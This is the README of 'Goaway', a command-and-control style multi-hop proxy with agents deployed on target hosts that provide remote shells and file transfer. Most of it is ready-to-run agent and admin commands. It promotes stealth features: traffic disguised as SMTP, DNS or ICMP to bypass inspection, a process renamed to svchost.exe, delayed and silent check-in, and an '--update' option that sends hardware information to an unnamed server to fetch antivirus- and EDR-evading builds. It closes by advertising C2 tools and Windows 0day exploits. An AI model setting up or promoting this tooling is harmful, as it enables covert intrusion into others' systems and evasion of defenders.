# Goaway

> A deeply developed multi-hop proxy tool, designed for penetration testing and security research

**[English](README.md)** | [中文](README_CN.md) | [Deutsch](README_DE.md) | [Français](README_FR.md) | [日本語](README_JP.md) | [한국어](README_KO.md) | [Русский](README_RU.md)

Goaway V2.2 is a deeply customized version that has undergone multiple rounds of security hardening, protocol disguise enhancement, and feature expansion. While maintaining architectural compatibility, it adds advanced features such as SMTP traffic disguise, HMAC-SHA256 pre-authentication, HKDF key derivation, CRC32 message integrity, HTTP proxy, auto-update, and more — suitable for environments with stricter traffic auditing and security detection.

---

## Features

### Original Features

- User-friendly admin interaction with command auto-completion and history
- Clear node topology management
- Rich node information display
- Active/passive connections between nodes
- Reconnection support between nodes
- Nodes can connect via SOCKS5/HTTP proxies
- Nodes can connect via SSH tunnels
- Inter-node traffic selectable as TCP/WS/SMTP
- Multi-hop SOCKS5 proxying with UDP/TCP and IPv4/IPv6 support
- Nodes can access arbitrary hosts via SSH
- Remote shell
- File upload/download
- Local/remote port mapping
- Port reuse
- Start/stop services as needed
- Mutual authentication between nodes
- Traffic encryption with TLS/AES-256-GCM
- Multi-platform support (Linux/Mac/Windows/MIPS/ARM)

### Enhancement Phase 2

- **SMTP Traffic Disguise**: Inter-node traffic appears as SMTP mail sessions, bypassing DPI/traffic auditing
- **Adjustable Admin Heartbeat Interval**: `--heartbeat-interval` parameter, default 10 seconds
- **Agent Delayed Online**: `--delay` parameter, random wait 0\~N seconds before first connection
- **Banner Version Tag**: V2.2

### Enhancement Phase 3

- **HMAC-SHA256 Pre-authentication**: Replaces MD5, introduces timestamp anti-replay (±60 second window)
- **HKDF-SHA256 Key Derivation**: Replaces zero-padding, strengthens AES key space
- **CRC32 Message Integrity Check**: Header Checksum field added
- **Enhanced SMTP Disguise**: Multi-line 250 responses, crypto/rand randomness, email header randomization, `--smtp-domain`/`--smtp-jitter` parameters
- **Custom WebSocket Path**: `--ws-path`/`--ws-protocol` parameters, recursion depth limit (max 8)
- **YAML Configuration File Support**: `--config` parameter
- **Token Bucket Bandwidth Limiting**: `--bandwidth` parameter
- **Structured Logging System**: `--log-level`/`--log-file` parameters
- **HTTP Proxy Support**: `httpproxy` command with CONNECT method
- **Graceful Shutdown**: `--grace-timeout` parameter
- **File Transfer MD5 Verification**: Automatic integrity check on upload/download
- **Shell Timeout Control**: `--shell-timeout` parameter
- **Process Name Disguise**: `--procname` parameter
- **Custom TLS Certificates**: `--cert`/`--key` parameters
- **SOCKS5 TCPBind**: Full RFC 1928 implementation
- **Evasion Auto-Update**: `--update` parameter

### Enhancement Phase 4

- **Trojan Protocol**: Fully reuses TLS/HTTPS traffic characteristics, nearly impossible for DPI to identify, maximum penetration capability for multi-layer firewall scenarios
- **VMess/VLESS Protocol**: Supports TCP/WS transport, TLS encryption, traffic disguise, and multiplexing; balanced performance and stealth in multi-level scenarios
- **SSH Tunnel Enhancement**: ProxyJump/ProxyCommand multi-hop cascading, bidirectional port forwarding, SSH over HTTPS, certificate authentication, ControlMaster multiplexing
- **WireGuard Layer-3 Tunnel**: Lightweight high-performance, native encryption (ChaCha20-Poly1305), NAT traversal, multi-level peer cascading
- **IPSec (IKEv2) Layer-3 Tunnel**: Compliance-grade, AES-256-GCM strong encryption, fine-grained access control, multi-level tunnel nesting, dead peer detection/rekey, NAT traversal
- **ICMP Tunnel**: Extreme scenarios where only ICMP is allowed; encapsulates proxy traffic in ICMP Echo packets for multi-level penetration
- **DNS Tunnel**: DoH/DoT encrypted DNS forwarding + DNS packet encapsulation for proxy traffic, solving DNS hijacking and extreme scenario penetration

---

## Build

### Using Makefile

```bash
make              # Build all platforms
make linux_admin  # Build Linux admin only
make linux_agent  # Build Linux agent only
make windows_admin # Build Windows admin only
make windows_agent # Build Windows agent only
```

### Manual Build

```bash
# Windows x64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin.exe admin/admin_win.go
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent.exe agent/agent.go

# Linux x64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin admin/admin.go
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent agent/agent.go
```

---

## Usage

### Roles

Goaway has two roles:

- `admin` — The controller used by the operator
- `agent` — The node deployed on a target host

### Terminology

- **Node**: Either `admin` or `agent`
- **Active mode**: The current node actively connects to another node
- **Passive mode**: The current node listens on a specific port, waiting for another node to connect
- **Upstream**: Traffic between the current node and its parent node
- **Downstream**: Traffic between the current node and all of its child nodes

### Quick Start

```bash
# Admin passive listening
./goaway_admin -l 9999 -s 123

# Agent active connection
./goaway_agent -c <admin_ip>:9999 -s 123
```

---

## Parameter Reference

### Admin Parameters

| Parameter              | Description                                                                                                                 |
| ---------------------- | --------------------------------------------------------------------------------------------------------------------------- |
| `-l`                   | Passive mode listening address `[ip]:<port>`                                                                                |
| `-s`                   | Communication encryption key, must be consistent across all nodes                                                           |
| `-c`                   | Active mode target node address                                                                                             |
| `--socks5-proxy`       | SOCKS5 proxy address                                                                                                        |
| `--socks5-proxyu`      | SOCKS5 proxy username                                                                                                       |
| `--socks5-proxyp`      | SOCKS5 proxy password                                                                                                       |
| `--http-proxy`         | HTTP proxy address                                                                                                          |
| `--down`               | Downstream protocol type, default raw, options: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--tls-enable`         | Enable TLS encryption                                                                                                       |
| `--domain`             | TLS SNI / WebSocket domain name                                                                                             |
| `--heartbeat`          | Enable heartbeat packets                                                                                                    |
| `-smtp`                | Downstream SMTP disguise (equivalent to `--down smtp`)                                                                      |
| `--heartbeat-interval` | Heartbeat interval in seconds (default: 10, must use with `--heartbeat`)                                                    |
| `--cert`               | TLS certificate file path                                                                                                   |
| `--key`                | TLS key file path                                                                                                           |
| `--smtp-domain`        | SMTP domain for disguise                                                                                                    |
| `--smtp-jitter`        | SMTP send jitter in ms (default: 60)                                                                                        |
| `--ws-path`            | WebSocket upgrade path (default: `/api/v1/stream`)                                                                          |
| `--ws-protocol`        | WebSocket sub-protocol                                                                                                      |
| `--config`             | YAML config file path                                                                                                       |
| `--bandwidth`          | Bandwidth limit (e.g. `100KB`, `1MB`)                                                                                       |
| `--log-level`          | Log level: silent/error/warn/info/debug                                                                                     |
| `--log-file`           | Log file path                                                                                                               |
| `--grace-timeout`      | Graceful shutdown timeout in seconds (default: 5)                                                                           |
| `--update`             | Enable VIP evasion auto-update                                                                                         |
| `--trojan-pass`        | Trojan protocol password                                                                                                    |
| `--trojan-sni`         | Trojan TLS SNI domain                                                                                                       |
| `--vmess-uuid`         | VMess protocol UUID                                                                                                         |
| `--vmess-alterid`      | VMess alter ID (default: 0)                                                                                                 |
| `--vmess-security`     | VMess security: aes-128-gcm/chacha20-poly1305/auto                                                                          |
| `--vless-uuid`         | VLESS protocol UUID                                                                                                         |
| `--vless-flow`         | VLESS flow control (e.g. xtls-rprx-vision)                                                                                  |
| `--ssh-proxyjump`      | SSH ProxyJump chain (user\@host:port,...)                                                                                   |
| `--ssh-over-https`     | Wrap SSH in HTTPS tunnel                                                                                                    |
| `--ssh-cert`           | SSH certificate file path                                                                                                   |
| `--ssh-mux`            | Enable SSH ControlMaster multiplexing                                                                                       |
| `--wg-privatekey`      | WireGuard private key                                                                                                       |
| `--wg-publickey`       | WireGuard peer public key                                                                                                   |
| `--wg-endpoint`        | WireGuard peer endpoint address                                                                                             |
| `--wg-allowedips`      | WireGuard allowed IPs (default: 0.0.0.0/0)                                                                                  |
| `--wg-listenport`      | WireGuard local listen port                                                                                                 |
| `--wg-keepalive`       | WireGuard keepalive interval in seconds (default: 25)                                                                       |
| `--ipsec-presharedkey` | IPSec pre-shared key                                                                                                        |
| `--ipsec-leftcert`     | IPSec left certificate path                                                                                                 |
| `--ipsec-rightcert`    | IPSec right certificate path                                                                                                |
| `--ipsec-ike`          | IPSec IKE proposal (default: aes256gcm16-sha2\_256-modp2048)                                                                |
| `--ipsec-esp`          | IPSec ESP proposal (default: aes256gcm16-sha2\_256)                                                                         |
| `--icmp-server`        | ICMP tunnel server address                                                                                                  |
| `--icmp-size`          | ICMP tunnel packet size (default: 1024)                                                                                     |
| `--dns-domain`         | DNS tunnel domain name                                                                                                      |
| `--dns-doh`            | Use DNS over HTTPS                                                                                                          |
| `--dns-dot`            | Use DNS over TLS                                                                                                            |
| `--dns-upstream`       | DNS upstream server address                                                                                                 |

### Agent Parameters

| Parameter              | Description                                                                                                                 |
| ---------------------- | --------------------------------------------------------------------------------------------------------------------------- |
| `-l`                   | Passive mode listening address `[ip]:<port>`                                                                                |
| `-s`                   | Communication encryption key                                                                                                |
| `-c`                   | Active mode target node address                                                                                             |
| `--socks5-proxy`       | SOCKS5 proxy address                                                                                                        |
| `--socks5-proxyu`      | SOCKS5 proxy username                                                                                                       |
| `--socks5-proxyp`      | SOCKS5 proxy password                                                                                                       |
| `--http-proxy`         | HTTP proxy address                                                                                                          |
| `--reconnect`          | Reconnect interval in seconds                                                                                               |
| `--rehost`             | Port reuse IP address                                                                                                       |
| `--report`             | Port reuse port number                                                                                                      |
| `--up`                 | Upstream protocol type, default raw, options: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns`   |
| `--down`               | Downstream protocol type, default raw, options: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--cs`                 | Shell encoding, default utf-8, option: gbk                                                                                  |
| `--tls-enable`         | Enable TLS encryption                                                                                                       |
| `--domain`             | TLS SNI / WebSocket domain name                                                                                             |
| `-smtp`                | Upstream SMTP disguise (equivalent to `--up smtp`)                                                                          |
| `--delay`              | Random delay 0\~N seconds before first connection                                                                           |
| `--cert`               | TLS certificate file path                                                                                                   |
| `--key`                | TLS key file path                                                                                                           |
| `--smtp-domain`        | SMTP domain for disguise                                                                                                    |
| `--smtp-jitter`        | SMTP send jitter in ms (default: 60)                                                                                        |
| `--ws-path`            | WebSocket upgrade path (default: `/api/v1/stream`)                                                                          |
| `--ws-protocol`        | WebSocket sub-protocol                                                                                                      |
| `--config`             | YAML config file path                                                                                                       |
| `--bandwidth`          | Bandwidth limit (e.g. `100KB`, `1MB`)                                                                                       |
| `--log-level`          | Log level: silent/error/warn/info/debug                                                                                     |
| `--log-file`           | Log file path                                                                                                               |
| `--grace-timeout`      | Graceful shutdown timeout in seconds (default: 5)                                                                           |
| `--shell-timeout`      | Shell command timeout in seconds (0=unlimited)                                                                              |
| `--procname`           | Process name disguise                                                                                                       |
| `--update`             | Enable VIP evasion auto-update                                                                                         |
| `--trojan-pass`        | Trojan protocol password                                                                                                    |
| `--trojan-sni`         | Trojan TLS SNI domain                                                                                                       |
| `--vmess-uuid`         | VMess protocol UUID                                                                                                         |
| `--vmess-alterid`      | VMess alter ID (default: 0)                                                                                                 |
| `--vmess-security`     | VMess security: aes-128-gcm/chacha20-poly1305/auto                                                                          |
| `--vless-uuid`         | VLESS protocol UUID                                                                                                         |
| `--vless-flow`         | VLESS flow control (e.g. xtls-rprx-vision)                                                                                  |
| `--ssh-proxyjump`      | SSH ProxyJump chain (user\@host:port,...)                                                                                   |
| `--ssh-over-https`     | Wrap SSH in HTTPS tunnel                                                                                                    |
| `--ssh-cert`           | SSH certificate file path                                                                                                   |
| `--ssh-mux`            | Enable SSH ControlMaster multiplexing                                                                                       |
| `--wg-privatekey`      | WireGuard private key                                                                                                       |
| `--wg-publickey`       | WireGuard peer public key                                                                                                   |
| `--wg-endpoint`        | WireGuard peer endpoint address                                                                                             |
| `--wg-allowedips`      | WireGuard allowed IPs (default: 0.0.0.0/0)                                                                                  |
| `--wg-listenport`      | WireGuard local listen port                                                                                                 |
| `--wg-keepalive`       | WireGuard keepalive interval in seconds (default: 25)                                                                       |
| `--ipsec-presharedkey` | IPSec pre-shared key                                                                                                        |
| `--ipsec-leftcert`     | IPSec left certificate path                                                                                                 |
| `--ipsec-rightcert`    | IPSec right certificate path                                                                                                |
| `--ipsec-ike`          | IPSec IKE proposal (default: aes256gcm16-sha2\_256-modp2048)                                                                |
| `--ipsec-esp`          | IPSec ESP proposal (default: aes256gcm16-sha2\_256)                                                                         |
| `--icmp-server`        | ICMP tunnel server address                                                                                                  |
| `--icmp-size`          | ICMP tunnel packet size (default: 1024)                                                                                     |
| `--dns-domain`         | DNS tunnel domain name                                                                                                      |
| `--dns-doh`            | Use DNS over HTTPS                                                                                                          |
| `--dns-dot`            | Use DNS over TLS                                                                                                            |
| `--dns-upstream`       | DNS upstream server address                                                                                                 |

---

## SMTP Traffic Disguise

### How It Works

Inter-node TCP traffic appears as SMTP mail sessions on the wire, making it more likely to pass DPI, traffic auditing, or security devices as "normal email activity."

| Phase        | Description                                                                                              |
| ------------ | -------------------------------------------------------------------------------------------------------- |
| Handshake    | Server sends `220 ... ESMTP`, client sends `EHLO <random>`, server responds with multi-line `250-XXX`    |
| Each message | `MAIL FROM` / `RCPT TO` / `DATA`, body has random Subject + base64(payload), terminated with `\r\n.\r\n` |
| Timing       | Random 0\~N ms delay before sending (`--smtp-jitter`), breaking timing patterns                          |

### Usage Notes

Admin and Agent **must both use SMTP** (you cannot mix SMTP on one end with raw on the other).

```bash
# Admin
./goaway_admin -l 9999 -s 123 --smtp

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp
```

### SMTP Enhancement Parameters

```bash
# Custom email domain
./goaway_admin -l 9999 -s 123 --smtp --smtp-domain mail.example.com

# Custom send jitter range
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp --smtp-jitter 120
```

**YAML Config**: `config/smtp_tls.yaml`

```bash
./goaway_admin --config config/smtp_tls.yaml
./goaway_agent --config config/smtp_tls.yaml
```

---

## VIP Auto-Evasion Update

When the `--update` parameter is enabled, it automatically sends hardware information with VIP evasion update permission to the real-time VIP evasion version update server. It can download updates that bypass detection by security software such as Falcon, FireEye, Trend Micro, Kaspersky, and others.

```bash
# Use default update server
./goaway_agent --update

./goaway_admin --update 
```

---

## Security Features

### Trojan Protocol

Fully reuses TLS/HTTPS traffic characteristics, making it nearly impossible for DPI to identify. Trojan uses SHA224 password hash for authentication, and traffic appears as standard HTTPS.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down trojan --trojan-pass mypassword --trojan-sni example.com

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up trojan --trojan-pass mypassword --trojan-sni example.com
```

**YAML Config**: `config/trojan.yaml`

```bash
./goaway_admin --config config/trojan.yaml
./goaway_agent --config config/trojan.yaml
```

### VMess/VLESS Protocol

VMess supports AES-128-GCM/Chacha20-Poly1305 encryption. VLESS relies on outer TLS encryption, lightweight and efficient.

```bash
# VMess
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vmess --vmess-uuid "uuid-here" --vmess-security aes-128-gcm

# VLESS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vless --vless-uuid "uuid-here" --vless-flow xtls-rprx-vision
```

**YAML Config**: `config/vmess.yaml` / `config/vless.yaml`

```bash
./goaway_agent --config config/vmess.yaml
./goaway_agent --config config/vless.yaml
```

### SSH Tunnel Enhancement

Supports ProxyJump multi-hop cascading, SSH over HTTPS, certificate authentication, and ControlMaster multiplexing.

```bash
# ProxyJump multi-hop cascading
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-proxyjump "user1@jump1:22,user2@jump2:22"

# SSH over HTTPS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-over-https

# Certificate auth + multiplexing
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-cert /path/to/cert --ssh-mux
```

**YAML Config**: `config/ssh_tunnel.yaml`

```bash
./goaway_agent --config config/ssh_tunnel.yaml
```

### WireGuard Layer-3 Tunnel

Lightweight high-performance, native ChaCha20-Poly1305 encryption, strong NAT traversal capability.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 192.168.1.100:51820

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 10.0.0.1:51820
```

**YAML Config**: `config/wireguard.yaml`

```bash
./goaway_admin --config config/wireguard.yaml
./goaway_agent --config config/wireguard.yaml
```

### IPSec (IKEv2) Layer-3 Tunnel

Required for compliance scenarios, supports AES-256-GCM strong encryption, dead peer detection/rekey, and NAT traversal.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down ipsec --ipsec-presharedkey mypsk --ipsec-ike aes256gcm16-sha2_256-modp2048

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ipsec --ipsec-presharedkey mypsk
```

**YAML Config**: `config/ipsec.yaml`

```bash
./goaway_admin --config config/ipsec.yaml
./goaway_agent --config config/ipsec.yaml
```

### ICMP Tunnel

Extreme scenarios where only ICMP is allowed; encapsulates proxy traffic in ICMP Echo packets.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down icmp --icmp-server 0.0.0.0

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up icmp --icmp-server 192.168.1.100
```

**YAML Config**: `config/icmp.yaml`

```bash
./goaway_admin --config config/icmp.yaml
./goaway_agent --config config/icmp.yaml
```

### DNS Tunnel

Supports DoH/DoT encrypted DNS forwarding and DNS packet encapsulation for proxy traffic.

```bash
# DNS tunnel
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com

# DoH encrypted DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-doh --dns-upstream dns.google

# DoT encrypted DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-dot --dns-upstream dns.google
```

**YAML Config**: `config/dns.yaml`

```bash
./goaway_agent --config config/dns.yaml
```

### HMAC-SHA256 Pre-authentication

Replaces the original MD5 authentication with HMAC-SHA256 generating 32-byte authentication tokens, and introduces 8-byte timestamps for anti-replay protection (±60 second window).

### HKDF-SHA256 Key Derivation

AES key derivation upgraded from zero-padding to HKDF-SHA256, using `goaway-aes-key` as salt and `V2.2` as info parameter, significantly strengthening the key space.

### CRC32 Message Integrity

Message Header includes a Checksum field, computed during `ConstructData` and verified during `DeconstructData`, ensuring message integrity.

### Custom TLS Certificates

Supports custom TLS certificates instead of dynamically generated ones, improving stealth:

```bash
# Admin
./goaway_admin -l 9999 -s 123 --tls-enable --cert config/server.crt --key config/server.key

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --tls-enable --domain example.com --cert ca.crt
```

**YAML Config**: `config/smtp_tls.yaml` (includes TLS configuration example)

---

## Port Reuse

### SO\_REUSEPORT/SO\_REUSEADDR Mode

Primarily supports Windows and macOS. Linux may also work but with more restrictions.

```bash
# Admin
./goaway_admin -c 192.168.0.105:80 -s 123

# Agent
./goaway_agent --report 80 --rehost 192.168.0.105 -s 123
```

**YAML Config**: `config/port_reuse.yaml`

```bash
./goaway_agent --config config/port_reuse.yaml
```

### IPTABLES Mode

Linux only, requires root privileges.

```bash
# Agent
./goaway_agent --report 22 -l 10000 -s 123

# Enable port reuse rules
python script/reuse.py --start --rhost xxx.xxx.xxx.xxx --rport 22

# Disable port reuse rules
python script/reuse.py --stop --rhost xxx.xxx.xxx.xxx --rport 22
```

---

## Building a Multi-Level Network

```bash
# Step 1: Admin listens
./goaway_admin -l 9999 -s 123

# Step 2: Agent-1 connects to Admin
./goaway_agent -c 127.0.0.1:9999 -s 123

# Step 3: Agent-2 listens passively
./goaway_agent -l 10000 -s 123

# Step 4: In Admin console, add Agent-2 to the network
# Type: use 0 -> connect <agent2_ip>:10000

# Step 5: Or make Agent-1 listen on a new port
# Type: use 0 -> listen -> select 1.Normal Passive -> enter 10001

# Step 6: Agent-3 connects to Agent-1
./goaway_agent -c 127.0.0.1:10001 -s 123
```

---

## Complete Usage Examples

### SMTP + TLS + Heartbeat

```bash
# Admin (listening on 1592, key 123, SMTP + TLS + heartbeat)
./goaway_admin -l 1592 -s 123 --smtp --tls-enable --heartbeat --heartbeat-interval 30

# Agent (connect to 192.168.1.100:1592, delay 0~120 seconds before connecting)
./goaway_agent -c 192.168.1.100:1592 -s 123 --smtp --tls-enable --domain 192.168.1.100 --delay 120
```

### WebSocket + Custom Path + Bandwidth Limit

```bash
# Admin
./goaway_admin -l 8080 -s 123 --down ws --ws-path /api/chat --bandwidth 100KB

# Agent
./goaway_agent -c 192.168.1.100:8080 -s 123 --up ws --ws-path /api/chat
```

**YAML Config**: `config/websocket.yaml`

```bash
./goaway_admin --config config/websocket.yaml
./goaway_agent --config config/websocket.yaml
```

### Stealth Penetration Configuration

```bash
# Process disguise + delayed online + silent logging
./goaway_agent -c 192.168.1.100:9999 -s 123 --up smtp --smtp-domain mail.corporate.com --tls-enable --domain mail.corporate.com --procname svchost.exe --delay 300 --log-level silent --bandwidth 200KB
```

**YAML Config**: `config/stealth.yaml`

```bash
./goaway_agent --config config/stealth.yaml
```

### Proxy Chain Configuration

```bash
# Connect through SOCKS5 proxy
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ws --socks5-proxy 127.0.0.1:1080 --socks5-proxyu user --socks5-proxyp pass
```

**YAML Config**: `config/proxy_chain.yaml`

```bash
./goaway_agent --config config/proxy_chain.yaml
```

### Multi-Level Network Configuration

**YAML Config**: `config/multi_hop.yaml` / `config/basic.yaml`

```bash
# Admin with basic configuration
./goaway_admin --config config/basic.yaml

# Agent with multi-hop configuration
./goaway_agent --config config/multi_hop.yaml
```

### YAML Configuration File Overview

All configuration files are located in the `config/` directory, loaded with the `--config` parameter:

| Config File               | Description                                                    | Role        |
| ------------------------- | -------------------------------------------------------------- | ----------- |
| `config/basic.yaml`       | Basic Admin/Agent configuration                                | Admin       |
| `config/smtp_tls.yaml`    | SMTP + TLS + heartbeat configuration                           | Admin/Agent |
| `config/websocket.yaml`   | WebSocket custom path + bandwidth limit                        | Admin/Agent |
| `config/trojan.yaml`      | Trojan protocol configuration                                  | Admin/Agent |
| `config/vmess.yaml`       | VMess protocol configuration                                   | Agent       |
| `config/vless.yaml`       | VLESS protocol configuration                                   | Agent       |
| `config/ssh_tunnel.yaml`  | SSH tunnel configuration                                       | Agent       |
| `config/wireguard.yaml`   | WireGuard layer-3 tunnel configuration                         | Admin/Agent |
| `config/ipsec.yaml`       | IPSec (IKEv2) tunnel configuration                             | Admin/Agent |
| `config/icmp.yaml`        | ICMP tunnel configuration                                      | Admin/Agent |
| `config/dns.yaml`         | DNS tunnel configuration (with DoH/DoT)                        | Agent       |
| `config/multi_hop.yaml`   | Multi-hop mixed protocol configuration                         | Admin/Agent |
| `config/stealth.yaml`     | Stealth penetration config (process disguise + delay + silent) | Agent       |
| `config/port_reuse.yaml`  | Port reuse configuration                                       | Agent       |
| `config/proxy_chain.yaml` | SOCKS5/HTTP proxy chain configuration                          | Agent       |

```yaml
# config/basic.yaml example
listen: "9999"
secret: "mypassword"
heartbeat: true
heartbeat_interval: 30
log_level: "warn"
grace_timeout: 5
```

```bash
./goaway_admin --config config/basic.yaml
```

---

## Command Reference

### Main Panel Commands

| Command    | Description                     |
| ---------- | ------------------------------- |
| `help`     | Show help information           |
| `detail`   | Display connected nodes' detail |
| `topo`     | Display nodes' topology         |
| `use <id>` | Select the target node          |
| `exit`     | Exit Goaway                     |

### Node Panel Commands

| Command                               | Description                                        |
| ------------------------------------- | -------------------------------------------------- |
| `help`                                | Show help information                              |
| `status`                              | Show node status (socks/forward/backward)          |
| `listen`                              | Start port listening on current node               |
| `addmemo <string>`                    | Add memo for current node                          |
| `delmemo`                             | Delete memo of current node                        |
| `ssh <ip:port>`                       | Start SSH through current node                     |
| `shell`                               | Start an interactive shell on current node         |
| `socks <lport> [user] [pass]`         | Start a SOCKS5 server                              |
| `stopsocks`                           | Shut down SOCKS5 services                          |
| `httpproxy <lport>`                   | Start an HTTP proxy                                |
| `connect <ip:port>`                   | Connect to a new node                              |
| `sshtunnel <ip:sshport> <agent port>` | Use SSH tunnel to add node to topology             |
| `upload <local> <remote>`             | Upload file to current node                        |
| `download <remote> <local>`           | Download file from current node                    |
| `forward <lport> <ip:port>`           | Forward local port to specific remote ip:port      |
| `stopforward`                         | Shut down forward services                         |
| `backward <rport> <lport>`            | Backward remote port (agent) to local port (admin) |
| `stopbackward`                        | Shut down backward services                        |
| `shutdown`                            | Terminate current node                             |
| `back`                                | Back to parent panel                               |
| `exit`                                | Exit Goaway                                        |

---

## Reconnection Mechanism

- Nodes started in active mode without `--reconnect` will actively disconnect when the parent node goes offline
- Nodes with `--reconnect` set will attempt to reconnect at the specified interval
- Nodes started in passive mode will not actively disconnect; they will re-listen on the specified port
- When reconnecting, always connect to the **head node** of the missing branch

---

## Important Notes

1. **TLS Consistency**: Admin and Agent must both enable or both disable `--tls-enable`
2. **SMTP Consistency**: Both ends must consistently choose SMTP or raw; mixing is not allowed
3. **Domain Name**: Agent's `--domain` should be the Admin's IP or domain name (for TLS SNI)
4. **IPTABLES Cleanup**: `kill -9` cannot automatically clean up iptables rules; manually run `reuse.py --stop`
5. **Node Offline**: When a node goes offline, all related socks/forward/backward services are forcibly stopped
6. **File Verification**: Upload/download files are automatically verified with MD5 integrity checks
7. **Process Disguise**: `--procname` can modify the displayed process name for enhanced stealth

---

## Technical Architecture

```
┌─────────────┐         ┌─────────────┐         ┌─────────────┐
│   Admin     │◄───────►│   Agent-1   │◄───────►│   Agent-2   │
│ (Controller)│         │   (Node)    │         │ (Child Node)│
└─────────────┘         └─────────────┘         └─────────────┘
```

### Core Modules

| Module                 | Path                                                | Description                                                        |
| ---------------------- | --------------------------------------------------- | ------------------------------------------------------------------ |
| AES-256-GCM Encryption | `crypto/aes.go`                                     | HKDF-SHA256 key derivation + AES-GCM encryption/decryption         |
| Gzip Compression       | `crypto/gzip.go`                                    | Data compression/decompression                                     |
| Pre-authentication     | `share/preauth.go`                                  | HMAC-SHA256 + timestamp anti-replay                                |
| Communication Protocol | `protocol/`                                         | Raw/WebSocket/SMTP/Trojan/VMess/VLESS/SSH/WireGuard/IPSec/ICMP/DNS |
| SOCKS5 Proxy           | `admin/handler/socks.go` + `agent/handler/socks.go` | Full RFC 1928 implementation                                       |
| HTTP Proxy             | `admin/handler/httpproxy.go`                        | CONNECT method support                                             |
| Topology Management    | `admin/topology/topology.go`                        | Tree-based node topology                                           |
| Port Reuse             | `agent/initial/method.go`                           | SO\_REUSEPORT + IPTABLES                                           |
| VIP Evasion Update     | `share/updater.go`                                  | VIP evasion update check                                           |
| Configuration          | `share/config.go`                                   | YAML config parsing                                                |
| Logging                | `share/logger.go`                                   | Structured logging                                                 |
| Bandwidth Control      | `share/ratelimit.go`                                | Token bucket rate limiting                                         |
| Process Disguise       | `share/stealth.go`                                  | Process name modification                                          |

---

# How to Enable VIP Auto-Evasion Update

When the `--update` parameter is enabled, it automatically sends hardware information with VIP evasion update permission to the real-time VIP evasion version update server. It can download updates that bypass detection by security software such as Falcon, FireEye, Trend Micro, Kaspersky, and others.

- For new feature requests, contact `RutgerFlohil1@gmail.com`
- To activate VIP evasion update access, contact `RutgerFlohil1@gmail.com`
- For C2 tools, Windows 0day exploits, contact `RutgerFlohil1@gmail.com`

